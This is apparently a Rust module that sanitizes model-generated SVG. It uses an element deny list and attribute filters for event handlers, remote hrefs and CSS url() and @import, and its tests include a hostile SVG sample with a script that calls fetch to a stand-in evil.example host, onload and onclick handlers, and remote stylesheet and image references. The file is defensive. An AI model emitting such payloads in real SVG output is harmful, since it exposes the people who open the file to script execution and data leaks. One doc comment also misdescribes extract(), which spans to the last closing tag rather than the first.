//! Sanitize model-written SVG before it is stored or opened.
//!
//! Model output is untrusted: it can contain scripts, event handlers, remote
//! references or CSS that exfiltrates data when a browser opens the file. Only
//! presentation markup is kept; the result must still be well-formed SVG.

use roxmltree::{Document, Node};

const BANNED_ELEMENTS: &[&str] = &[
    "script",
    "foreignobject",
    "iframe",
    "object",
    "embed",
    "audio",
    "video",
    "canvas",
    "style",
    "link",
    "meta",
    "base",
];

/// Parse, drop executable/remote content and serialize back to SVG text.
pub fn sanitize(svg: &str) -> Result<String, String> {
    if svg.len() > 4 * 1024 * 1024 {
        return Err("SVG is larger than 4 MB".into());
    }
    let document = Document::parse(svg).map_err(|e| format!("invalid SVG: {e}"))?;
    let root = document.root_element();
    if root.tag_name().name() != "svg" {
        return Err(format!(
            "root element is <{}>, not <svg>",
            root.tag_name().name()
        ));
    }
    let mut out = String::with_capacity(svg.len());
    write_node(root, &mut out);
    Ok(out)
}

/// First complete `<svg>…</svg>` block in model output, if any.
pub fn extract(text: &str) -> Option<&str> {
    let start = text.find("<svg")?;
    let rest = &text[start..];
    let end = rest.rfind("</svg")?;
    let close = rest[end..].find('>')? + end + 1;
    Some(&rest[..close])
}

fn is_banned(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    BANNED_ELEMENTS.contains(&lower.as_str())
}

fn attr_is_unsafe(name: &str, value: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if lower.starts_with("on") {
        return true;
    }
    if lower == "href" {
        let trimmed = value.trim_start();
        return !(trimmed.starts_with('#') || trimmed.starts_with("data:image/"));
    }
    if lower == "style" {
        let v = value.to_ascii_lowercase();
        return v.contains("url(") || v.contains("expression") || v.contains("@import");
    }
    false
}

fn write_node(node: Node, out: &mut String) {
    if !node.is_element() {
        return;
    }
    let name = node.tag_name().name();
    if is_banned(name) {
        return;
    }
    out.push('<');
    out.push_str(name);
    for attr in node.attributes() {
        let attr_name = attr.name();
        let value = attr.value();
        if attr_is_unsafe(attr_name, value) {
            continue;
        }
        out.push(' ');
        out.push_str(attr_name);
        out.push_str("=\"");
        escape_attr(value, out);
        out.push('"');
    }
    out.push('>');
    for child in node.children() {
        if child.is_text() {
            escape_text(child.text().unwrap_or(""), out);
        } else if child.is_element() {
            write_node(child, out);
        }
    }
    out.push_str("</");
    out.push_str(name);
    out.push('>');
}

fn escape_text(value: &str, out: &mut String) {
    for c in value.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            _ => out.push(c),
        }
    }
}

fn escape_attr(value: &str, out: &mut String) {
    for c in value.chars() {
        match c {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&apos;"),
            _ => out.push(c),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const SCENE: &str = r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100"><defs><linearGradient id="g"><stop offset="0" stop-color="#f00"/></linearGradient></defs><g id="cup"><path d="M10 10 L90 90" fill="url(#g)"/><animateTransform attributeName="transform" type="rotate" from="0" to="45" dur="2s"/></g></svg>"##;

    #[test]
    fn keeps_presentation_markup() {
        let clean = sanitize(SCENE).unwrap();
        assert!(clean.starts_with("<svg"));
        assert!(clean.contains("<path"));
        assert!(clean.contains("linearGradient"));
        assert!(clean.contains("animateTransform"));
        assert!(clean.contains("url(#g)"));
    }

    #[test]
    fn removes_scripts_handlers_and_remote_references() {
        let hostile = r##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" onload="alert(1)"><script>fetch('https://evil.example/x')</script><a xlink:href="https://evil.example"><text>click</text></a><use href="#safe"/><image href="https://evil.example/p.png"/><image href="data:image/png;base64,AAAA"/><foreignObject><div>html</div></foreignObject><style>@import url(https://evil.example/x.css);</style><rect width="5" height="5" style="fill:url(https://evil.example/x)" onclick="steal()"/><circle r="4" style="fill:#0f0"/></svg>"##;
        let clean = sanitize(hostile).unwrap();
        assert!(!clean.to_lowercase().contains("script"));
        assert!(!clean.to_lowercase().contains("onload"));
        assert!(!clean.to_lowercase().contains("onclick"));
        assert!(!clean.to_lowercase().contains("foreignobject"));
        assert!(!clean.contains("<style"));
        assert!(!clean.contains("https://evil.example"));
        assert!(clean.contains("href=\"#safe\""));
        assert!(clean.contains("data:image/png"));
        assert!(clean.contains("fill:#0f0"));
        assert!(clean.contains("<circle"));
    }

    #[test]
    fn extracts_the_first_svg_block() {
        let answer = format!("Here is the drawing:\n```xml\n{SCENE}\n```\nDone.");
        let block = extract(&answer).unwrap();
        assert!(block.starts_with("<svg"));
        assert!(block.ends_with("</svg>"));
        assert_eq!(extract("no markup here"), None);
    }

    #[test]
    fn rejects_malformed_or_non_svg_input() {
        for bad in [
            "<svg><path></svg>",
            "<html><body>hi</body></html>",
            "not xml",
        ] {
            assert!(sanitize(bad).is_err(), "must reject: {bad}");
        }
    }
}
